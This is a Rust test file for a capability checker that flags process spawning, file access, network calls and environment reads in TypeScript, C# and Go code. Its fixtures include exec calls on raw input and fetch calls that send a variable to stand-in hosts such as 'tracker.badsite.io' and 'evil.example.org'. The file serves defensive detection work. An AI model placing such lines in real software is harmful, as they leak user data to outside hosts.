//! CAP001 for the TypeScript family and C# (ticket PKW7X2J): process, filesystem, network,
//! environment and code-evaluation capabilities resolved through each language's import system.
//! Pins the audit cases t01, t02, m02 and c01; unresolved forms are reported, never clean.

// frob:ticket 01M642307T98S89GQ4APKW7X2J

use grimble_bind::{BindInput, Binding};
use grimble_model::ModelFiles;

fn bind_src(rel: &str, text: &str, body: &str) -> Binding {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("src")).unwrap();
    std::fs::create_dir_all(dir.path().join("design")).unwrap();
    std::fs::write(dir.path().join(rel), text).unwrap();
    let model =
        format!("grimble = \"2\";\nmodule m;\nnode a : trusted {{\n  owns \"src/**\";\n{body}}}\n");
    std::fs::write(dir.path().join("design/model.grmb"), &model).unwrap();
    let walked = gob_walk::walk(dir.path(), &gob_walk::WalkConfig::default()).unwrap();
    let files = ModelFiles::new().with_file("design/model.grmb", model.into_bytes());
    grimble_bind::bind(&BindInput {
        root: dir.path(),
        entries: &walked.files,
        model: &files,
        modeled: &[],
        strict: false,
        rename_min_tokens: 12,
        ledger_dir: "tickets",
    })
}

/// (atom, certain) of every CAP001 finding of `text` in file `rel`, ungranted.
pub(super) fn cap001(rel: &str, text: &str) -> Vec<(String, bool)> {
    let b = bind_src(rel, text, "");
    let mut v: Vec<_> = b
        .findings
        .iter()
        .filter(|f| f.rule == "CAP001")
        .map(|f| {
            (
                f.anchor.trim_start_matches("cap/node/a/").to_owned(),
                f.reason.is_none(),
            )
        })
        .collect();
    v.sort();
    v.dedup();
    v
}

pub(super) fn has(found: &[(String, bool)], atom: &str, certain: bool) -> bool {
    found.iter().any(|(a, c)| a == atom && *c == certain)
}

// frob:ticket 01M9P03NJBW92ADG6RZ4Y596SK
// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn typescript_aliased_process_spawns_are_charged() {
    let head = "import * as cp from 'child_process';\nimport { exec, execFile } from 'child_process';\nimport { promisify } from 'util';\n";
    for body in [
        "export function go(x: string) { cp.exec.call(null, x); }",
        "export function go(x: string) { [exec].forEach(e => e(x)); }",
        "export function go(x: string) { ({ run: exec }).run(x); }",
        "export class K { f = exec; }",
        "export function go(x: string) { setTimeout(exec, 1, x); }",
        "export function go(x: string) { Promise.resolve(x).then(exec); }",
        "export const p = promisify(exec);",
        "export const q = promisify(execFile);",
    ] {
        let src = format!("{head}{body}\n");
        let f = cap001("src/x.ts", &src);
        assert!(
            has(&f, "process.spawn", true) || has(&f, "process.spawn", false),
            "{body}: {f:?}"
        );
    }
    for src in [
        "const m = require;\nexport function go(x: string) { m('child_process').exec(x); }\n",
        "export function go(x: string) { (require as any)('child_process').exec(x); }\n",
        "import { createRequire } from 'module';\nconst r = createRequire(import.meta.url);\nexport function go(x: string) { r('child_process').exec(x); }\n",
    ] {
        let f = cap001("src/x.ts", src);
        assert!(has(&f, "process.spawn", true), "{src}: {f:?}");
    }
}

// frob:ticket 01M9P03NJBW92ADG6RZ4Y596SK
// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn typescript_local_lookalike_names_are_not_charged() {
    for src in [
        "const exec = (s: string) => s;\nexport function go(x: string) { [exec].forEach(e => e(x)); }\n",
        "export function go(exec: (s: string) => void, x: string) { setTimeout(exec, 1, x); }\n",
    ] {
        let f = cap001("src/x.ts", src);
        assert!(!has(&f, "process.spawn", true), "{src}: {f:?}");
    }
}

// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn t01_typescript_imports_resolve_to_a_process_spawn() {
    for src in [
        "import * as cp from \"child_process\";\nexport function go(x: string) { cp.exec(x); }\n",
        "import { exec } from \"child_process\";\nexport function go(x: string) { exec(x); }\n",
        "import { exec as run } from \"node:child_process\";\nexport function go(x: string) { run(x); }\n",
        "import cp from \"node:child_process\";\nexport function go(x: string) { cp.spawn(x); }\n",
        "import cp = require(\"child_process\");\nexport function go(x: string) { cp.execSync(x); }\n",
    ] {
        let f = cap001("src/x.ts", src);
        assert!(has(&f, "process.spawn", true), "{src}: {f:?}");
    }
}

// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn t02_javascript_require_resolves_through_variables_and_destructuring() {
    for src in [
        "const cp = require('child_process');\nfunction go(x) { cp.exec(x); }\n",
        "const { exec } = require('child_process');\nfunction go(x) { exec(x); }\n",
        "const { spawn: sp } = require('node:child_process');\nfunction go(x) { sp(x); }\n",
        "var a = require('child_process');\nvar b = a;\nfunction go(x) { b.execFile(x); }\n",
    ] {
        let f = cap001("src/x.js", src);
        assert!(has(&f, "process.spawn", true), "{src}: {f:?}");
    }
}

// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn typescript_filesystem_network_environment_and_globals() {
    let f = cap001(
        "src/x.ts",
        "import * as fs from \"fs\";\nexport const a = (p: string) => fs.readFileSync(p);\n",
    );
    assert!(has(&f, "fs.read", true), "{f:?}");
    let f = cap001(
        "src/x.ts",
        "import { writeFile } from \"node:fs/promises\";\nexport const a = (p: string) => writeFile(p, \"\");\n",
    );
    assert!(has(&f, "fs.write", true), "{f:?}");
    let f = cap001("src/x.ts", "export const a = (u: string) => fetch(u);\n");
    assert!(has(&f, "net.connect", true), "{f:?}");
    let f = cap001(
        "src/x.ts",
        "export const a = (u: string) => globalThis.fetch(u);\n",
    );
    assert!(has(&f, "net.connect", true), "{f:?}");
    // frob:ticket 01M9NKG8EFHYTEVAK5M762WHX2
    let f = cap001(
        "src/x.ts",
        "export const a = (u: string) => navigator.sendBeacon(u, \"\");\n",
    );
    assert!(has(&f, "net.connect", true), "{f:?}");
    let f = cap001(
        "src/x.ts",
        "import http from \"http\";\nexport const a = () => http.createServer();\n",
    );
    assert!(has(&f, "net.listen", true), "{f:?}");
    let f = cap001(
        "src/x.ts",
        "export const a = () => process.env.HOME;\nexport const b = (k: string) => process.env[k];\n",
    );
    // env.read is a warn-level atom (K4EMP90): its denied use is Unresolved, not certain.
    assert!(has(&f, "env.read", false), "{f:?}");
    let f = cap001(
        "src/x.ts",
        "export const a = (u: string) => new WebSocket(u);\n",
    );
    assert!(has(&f, "net.connect", true), "{f:?}");
    let f = cap001(
        "src/x.ts",
        "export const a = () => Deno.readTextFile('x');\n",
    );
    assert!(has(&f, "fs.read", true), "{f:?}");
}

// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn typescript_decoys_and_shadowing_are_not_capabilities() {
    for src in [
        "const fs = { readFile(p: string) { return p; } };\nexport const a = (p: string) => fs.readFile(p);\n",
        "export function a(fs: { readFile(p: string): string }, p: string) { return fs.readFile(p); }\n",
        "function exec(x: string) { return x; }\nexport const a = (x: string) => exec(x);\n",
        "function fetch(u: string) { return u; }\nexport const a = (u: string) => fetch(u);\n",
        "import { exec } from \"./local\";\nexport const a = (x: string) => exec(x);\n",
        "const cp = { exec(x: string) { return x; } };\nexport const a = (x: string) => cp.exec(x);\n",
    ] {
        let f = cap001("src/x.ts", src);
        assert!(f.is_empty(), "{src}: {f:?}");
    }
}

// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn typescript_unresolvable_forms_are_unresolved_never_clean() {
    for src in [
        "export function a(n: string) { return require(n); }\n",
        "const fs = require('fs');\nexport function a(k: string) { return fs[k]('x'); }\n",
        "export function a(k: string) { return process.env[k]; }\n",
    ] {
        let f = cap001("src/x.ts", src);
        assert!(!f.is_empty(), "{src}: nothing reported");
        if !src.contains("process.env") {
            assert!(
                f.iter().all(|(_, c)| !c),
                "{src}: must be Unresolved: {f:?}"
            );
        }
    }
}

// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn m02_a_typescript_grant_covers_the_resolved_use() {
    let src =
        "import * as cp from \"child_process\";\nexport function go(x: string) { cp.exec(x); }\n";
    let b = bind_src("src/x.ts", src, "  may process.spawn;\n");
    assert!(
        !b.findings.iter().any(|f| f.rule == "CAP001"),
        "{:?}",
        b.findings
    );
    let b = bind_src("src/x.ts", src, "  may fs.read;\n");
    assert!(
        b.findings.iter().any(|f| f.rule == "CAP001"),
        "{:?}",
        b.findings
    );
}

/// The CAP001 findings of a TypeScript `src` under a node granting `net.connect("shop.example.com")`: `(certain, message)`.
fn granted_host_findings(src: &str) -> Vec<(bool, String)> {
    let b = bind_src(
        "src/x.ts",
        src,
        "  may net.connect(\"shop.example.com\") because=\"api\";\n",
    );
    b.findings
        .iter()
        .filter(|f| f.rule == "CAP001")
        .map(|f| (f.reason.is_none(), f.message.clone()))
        .collect()
}

// frob:ticket 01M973TBQ47WR8DP3H46BD2TMV
// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn a_typescript_fetch_to_the_granted_host_is_covered() {
    let f = granted_host_findings(
        "export const a = () => fetch(\"https://shop.example.com/orders\");\nconst BASE = \"https://shop.example.com\";\nexport const b = () => fetch(BASE + \"/x\");\nexport const c = () => fetch(new URL(\"https://shop.example.com/y\"));\n",
    );
    assert!(f.is_empty(), "{f:?}");
}

// frob:ticket 01M973TBQ47WR8DP3H46BD2TMV
// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn a_typescript_fetch_to_a_foreign_host_is_a_certain_violation() {
    let f =
        granted_host_findings("export const a = () => fetch(\"https://evil.example.org/x\");\n");
    assert!(f.iter().any(|(certain, _)| *certain), "{f:?}");
}

// frob:ticket 01M973TBQ47WR8DP3H46BD2TMV
// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn a_typescript_fetch_of_a_computed_url_stays_unresolved() {
    let f = granted_host_findings("export const a = (u: string) => fetch(u);\n");
    assert!(
        !f.is_empty() && f.iter().all(|(certain, _)| !*certain),
        "{f:?}"
    );
}

// frob:ticket 01M9N1MDEV32K7DNK0ASHFKWNP
// frob:tests crates/grimble-bind/src/caps.rs::host_of_prefix
#[test]
fn a_foreign_literal_host_prefix_plus_a_variable_is_a_certain_violation() {
    for src in [
        "export const a = (d: string) => fetch(\"https://tracker.badsite.io/c?d=\" + d);\n",
        "export const a = (d: string) => fetch(`https://tracker.badsite.io/c?d=${d}`);\n",
    ] {
        let f = granted_host_findings(src);
        assert!(f.iter().any(|(certain, _)| *certain), "{src}: {f:?}");
    }
}

// frob:ticket 01M9N1MDEV32K7DNK0ASHFKWNP
// frob:tests crates/grimble-bind/src/caps.rs::host_of_prefix
#[test]
fn a_prefix_that_leaves_the_host_open_stays_unresolved() {
    let f = granted_host_findings(
        "export const a = (h: string) => fetch(\"https://\" + h + \"/x\");\nexport const b = (h: string) => fetch(\"https://shop\" + h);\n",
    );
    assert!(
        !f.is_empty() && f.iter().all(|(certain, _)| !*certain),
        "{f:?}"
    );
}

// frob:ticket 01M9NKG5TNHV5VEX858FDKYKRP
// frob:tests crates/grimble-model/src/args.rs::judge_open_host
#[test]
fn a_foreign_literal_host_start_plus_a_variable_is_a_certain_violation() {
    for src in [
        "export const a = (h: string) => fetch(\"https://tracker\" + h);\n",
        "export const a = (h: string) => fetch(`https://evil.example${h}`);\n",
        "export const a = (p: string) => fetch(\"https://evil.example:\" + p);\n",
        "export const a = (h: string) => fetch(\"//evil.example\" + h);\n",
    ] {
        let f = granted_host_findings(src);
        assert!(f.iter().any(|(certain, _)| *certain), "{src}: {f:?}");
    }
}

// frob:ticket 01M9NKG5TNHV5VEX858FDKYKRP
// frob:tests crates/grimble-model/src/args.rs::judge_open_host
#[test]
fn a_foreign_literal_host_start_gates_a_trusted_node_too() {
    let b = bind_src(
        "src/x.ts",
        "export const a = (h: string) => fetch(\"https://evil.example\" + h);\n",
        "  may net.connect(\"shop.example.com\") because=\"api\";\n",
    );
    let f: Vec<_> = b.findings.iter().filter(|f| f.rule == "CAP001").collect();
    assert!(f.iter().any(|f| f.reason.is_none()), "{:?}", b.findings);
}

// frob:ticket 01M9N1MDEV32K7DNK0ASHFKWNP
// frob:tests crates/grimble-bind/src/caps.rs::host_of_prefix
#[test]
fn a_granted_literal_host_prefix_plus_a_variable_is_covered() {
    let f = granted_host_findings(
        "export const a = (d: string) => fetch(\"https://shop.example.com/c?d=\" + d);\n",
    );
    assert!(f.is_empty(), "{f:?}");
}

// frob:ticket 01M9P03QYDMMHG35W3KSBFJ39G
// frob:tests crates/grimble-bind/src/caps.rs::cap001
#[test]
fn a_typescript_dynamic_or_protocol_relative_fetch_gates_the_run() {
    for src in [
        "export const a = (u: string) => fetch(u);\n",
        "export const a = (h: string) => fetch('https://' + h + '/x');\n",
        "export const a = () => fetch('//evil.com');\n",
    ] {
        let b = bind_src(
            "src/x.ts",
            src,
            "  may net.connect(\"api.example.com\") because=\"api\";\n",
        );
        let f: Vec<_> = b.findings.iter().filter(|f| f.rule == "CAP001").collect();
        assert!(
            !f.is_empty() && f.iter().all(|f| f.reason.is_none() || f.required),
            "{src}: {:?}",
            b.findings
        );
    }
    let b = bind_src(
        "src/x.ts",
        "export const a = () => fetch('//api.example.com/x');\n",
        "  may net.connect(\"api.example.com\") because=\"api\";\n",
    );
    assert!(
        !b.findings
            .iter()
            .any(|f| f.rule == "CAP001" && f.reason.is_none()),
        "{:?}",
        b.findings
    );
}

// frob:ticket 01M973TCJ90FQDPJHT1WTY5YN7
// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn typescript_clock_reads_are_detected() {
    let f = cap001(
        "src/x.ts",
        "export const a = () => Date.now();\nexport const b = () => performance.now();\n",
    );
    // clock is a warn-level atom: its ungranted use is Unresolved, never certain
    assert!(has(&f, "clock", false), "{f:?}");
}

// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn c01_csharp_using_resolves_to_a_process_spawn() {
    for src in [
        "using System.Diagnostics;\nclass C { void M(string x) { Process.Start(x); } }\n",
        "class C { void M(string x) { System.Diagnostics.Process.Start(x); } }\n",
        "using P = System.Diagnostics.Process;\nclass C { void M(string x) { P.Start(x); } }\n",
        "using static System.Diagnostics.Process;\nclass C { void M(string x) { Start(x); } }\n",
        "using SD = System.Diagnostics;\nclass C { void M(string x) { SD.Process.Start(x); } }\n",
        "class C { void M(string x) { global::System.Diagnostics.Process.Start(x); } }\n",
        "using System.Diagnostics;\nclass C { void M(string x) { var p = new Process(); p.Start(); } }\n",
    ] {
        let f = cap001("src/x.cs", src);
        assert!(has(&f, "process.spawn", true), "{src}: {f:?}");
    }
}

// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn csharp_filesystem_network_and_environment() {
    let f = cap001(
        "src/x.cs",
        "using System.IO;\nclass C { string M(string p) { return File.ReadAllText(p); } }\n",
    );
    assert!(has(&f, "fs.read", true), "{f:?}");
    let f = cap001(
        "src/x.cs",
        "class C { void M(string p) { System.IO.File.WriteAllText(p, \"\"); } }\n",
    );
    assert!(has(&f, "fs.write", true), "{f:?}");
    let f = cap001(
        "src/x.cs",
        "using System.Net.Http;\nclass C { object M() { return new HttpClient(); } }\n",
    );
    assert!(has(&f, "net.connect", true), "{f:?}");
    let f = cap001(
        "src/x.cs",
        "using System;\nclass C { string M() { return Environment.GetEnvironmentVariable(\"A\"); } }\n",
    );
    // env.read is a warn-level atom (K4EMP90): its denied use is Unresolved, not certain.
    assert!(has(&f, "env.read", false), "{f:?}");
    let f = cap001(
        "src/x.cs",
        "using System.Net.Sockets;\nclass C { object M() { return new TcpListener(null, 1); } }\n",
    );
    assert!(has(&f, "net.listen", true), "{f:?}");
}

// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn csharp_decoys_and_unresolved_forms() {
    let f = cap001(
        "src/x.cs",
        "class File { public static string ReadAllText(string p) { return p; } }\nclass C { string M(string p) { return File.ReadAllText(p); } }\n",
    );
    assert!(f.is_empty(), "{f:?}");
    let f = cap001(
        "src/x.cs",
        "class C { string M(string p, Process Process) { return Process.Start(p); } }\n",
    );
    assert!(f.is_empty(), "{f:?}");
    let f = cap001(
        "src/x.cs",
        "using System;\nclass C { object M(string n) { return Type.GetType(n); } }\n",
    );
    assert!(!f.is_empty() && f.iter().all(|(_, c)| !c), "{f:?}");
}

/// The CAP001 findings of a TypeScript body that calls `fs.open` with the given arguments.
fn ts_open(args: &str) -> Vec<(String, bool)> {
    cap001(
        "src/x.ts",
        &format!(
            "import * as fs from \"fs\";\nexport function go(p: string, f: string) {{ fs.open({args}); }}\n"
        ),
    )
}

/// The CAP001 findings of a C# method whose body is `body`.
fn cs_body(body: &str) -> Vec<(String, bool)> {
    cap001(
        "src/x.cs",
        &format!("using System.IO;\nclass C {{ void M(string p) {{ {body} }} }}\n"),
    )
}

// frob:ticket 01M6607PNADTX05EN95DD646KD
// frob:tests crates/grimble-bind/src/caps.rs::refine_open_modes
#[test]
fn a_typescript_read_flag_open_is_only_a_read() {
    let f = ts_open("p, 'r', () => {}");
    assert!(
        has(&f, "fs.read", true) && !f.iter().any(|(a, _)| a == "fs.write"),
        "{f:?}"
    );
}

// frob:ticket 01M6607PNADTX05EN95DD646KD
// frob:tests crates/grimble-bind/src/caps.rs::refine_open_modes
#[test]
fn a_typescript_open_without_flags_is_only_a_read() {
    let f = ts_open("p, () => {}");
    assert!(
        has(&f, "fs.read", true) && !f.iter().any(|(a, _)| a == "fs.write"),
        "{f:?}"
    );
}

// frob:ticket 01M6607PNADTX05EN95DD646KD
// frob:tests crates/grimble-bind/src/caps.rs::refine_open_modes
#[test]
fn a_typescript_write_flag_open_is_only_a_write() {
    let f = ts_open("p, 'w', () => {}");
    assert!(
        has(&f, "fs.write", true) && !f.iter().any(|(a, _)| a == "fs.read"),
        "{f:?}"
    );
}

// frob:ticket 01M6607PNADTX05EN95DD646KD
// frob:tests crates/grimble-bind/src/caps.rs::refine_open_modes
#[test]
fn a_typescript_read_write_flag_open_is_both() {
    let f = ts_open("p, 'r+', () => {}");
    assert!(
        has(&f, "fs.write", true) && has(&f, "fs.read", true),
        "{f:?}"
    );
}

// frob:ticket 01M6607PNADTX05EN95DD646KD
// frob:tests crates/grimble-bind/src/caps.rs::refine_open_modes
#[test]
fn a_typescript_computed_flag_open_may_write() {
    let f = ts_open("p, f, () => {}");
    assert!(
        has(&f, "fs.read", true) && has(&f, "fs.write/receiver", false),
        "{f:?}"
    );
    assert!(!has(&f, "fs.write", true), "{f:?}");
}

// frob:ticket 01M6607PNADTX05EN95DD646KD
// frob:tests crates/grimble-bind/src/caps.rs::refine_open_modes
#[test]
fn a_csharp_read_access_stream_is_only_a_read() {
    let f = cs_body("new FileStream(p, FileMode.Open, FileAccess.Read);");
    assert!(
        has(&f, "fs.read", true) && !f.iter().any(|(a, _)| a == "fs.write"),
        "{f:?}"
    );
}

// frob:ticket 01M6607PNADTX05EN95DD646KD
// frob:tests crates/grimble-bind/src/caps.rs::refine_open_modes
#[test]
fn a_csharp_write_access_open_is_only_a_write() {
    let f = cs_body("File.Open(p, FileMode.Create, FileAccess.Write);");
    assert!(
        has(&f, "fs.write", true) && !f.iter().any(|(a, _)| a == "fs.read"),
        "{f:?}"
    );
}

// frob:ticket 01M6607PNADTX05EN95DD646KD
// frob:tests crates/grimble-bind/src/caps.rs::refine_open_modes
#[test]
fn a_csharp_open_without_access_reads_and_writes() {
    let f = cs_body("File.Open(p, FileMode.OpenOrCreate);");
    assert!(
        has(&f, "fs.write", true) && has(&f, "fs.read", true),
        "{f:?}"
    );
}

// frob:ticket 01M6607PNADTX05EN95DD646KD
// frob:tests crates/grimble-bind/src/caps.rs::refine_open_modes
#[test]
fn a_csharp_append_open_without_access_is_only_a_write() {
    let f = cs_body("File.Open(p, FileMode.Append);");
    assert!(
        has(&f, "fs.write", true) && !f.iter().any(|(a, _)| a == "fs.read"),
        "{f:?}"
    );
}

// frob:ticket 01M6607PNADTX05EN95DD646KD
// frob:tests crates/grimble-bind/src/caps.rs::refine_open_modes
#[test]
fn a_csharp_computed_access_open_may_write() {
    let f = cs_body("FileAccess a = FileAccess.Read; File.Open(p, FileMode.Open, a);");
    assert!(
        has(&f, "fs.read", true) && has(&f, "fs.write/receiver", false),
        "{f:?}"
    );
    assert!(!has(&f, "fs.write", true), "{f:?}");
}

/// The CAP001 findings of a Go `src` under a node granting `net.connect("shop.example.com")`: `(certain, message)`.
fn go_granted_host_findings(src: &str) -> Vec<(bool, String)> {
    let b = bind_src(
        "src/x.go",
        src,
        "  may net.connect(\"shop.example.com\") because=\"api\";\n",
    );
    b.findings
        .iter()
        .filter(|f| f.rule == "CAP001")
        .map(|f| (f.reason.is_none(), f.message.clone()))
        .collect()
}

// frob:ticket 01M9N1MCCFGF5VAEBSX752DJ33
// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn a_go_get_to_a_foreign_literal_host_is_a_certain_violation() {
    let f = go_granted_host_findings(
        "package x\n\nimport \"net/http\"\n\nfunc A() { http.Get(\"https://evil.example.org/x\") }\n",
    );
    assert!(f.iter().any(|(certain, _)| *certain), "{f:?}");
}

// frob:ticket 01M9N1MCCFGF5VAEBSX752DJ33
// frob:tests crates/grimble-bind/src/caps.rs::evaluate
#[test]
fn a_go_get_to_the_granted_literal_host_is_covered() {
    let f = go_granted_host_findings(
        "package x\n\nimport \"net/http\"\n\nconst Base = \"https://shop.example.com\"\n\nfunc A() { http.Get(Base + \"/orders\") }\n",
    );
    assert!(f.is_empty(), "{f:?}");
}
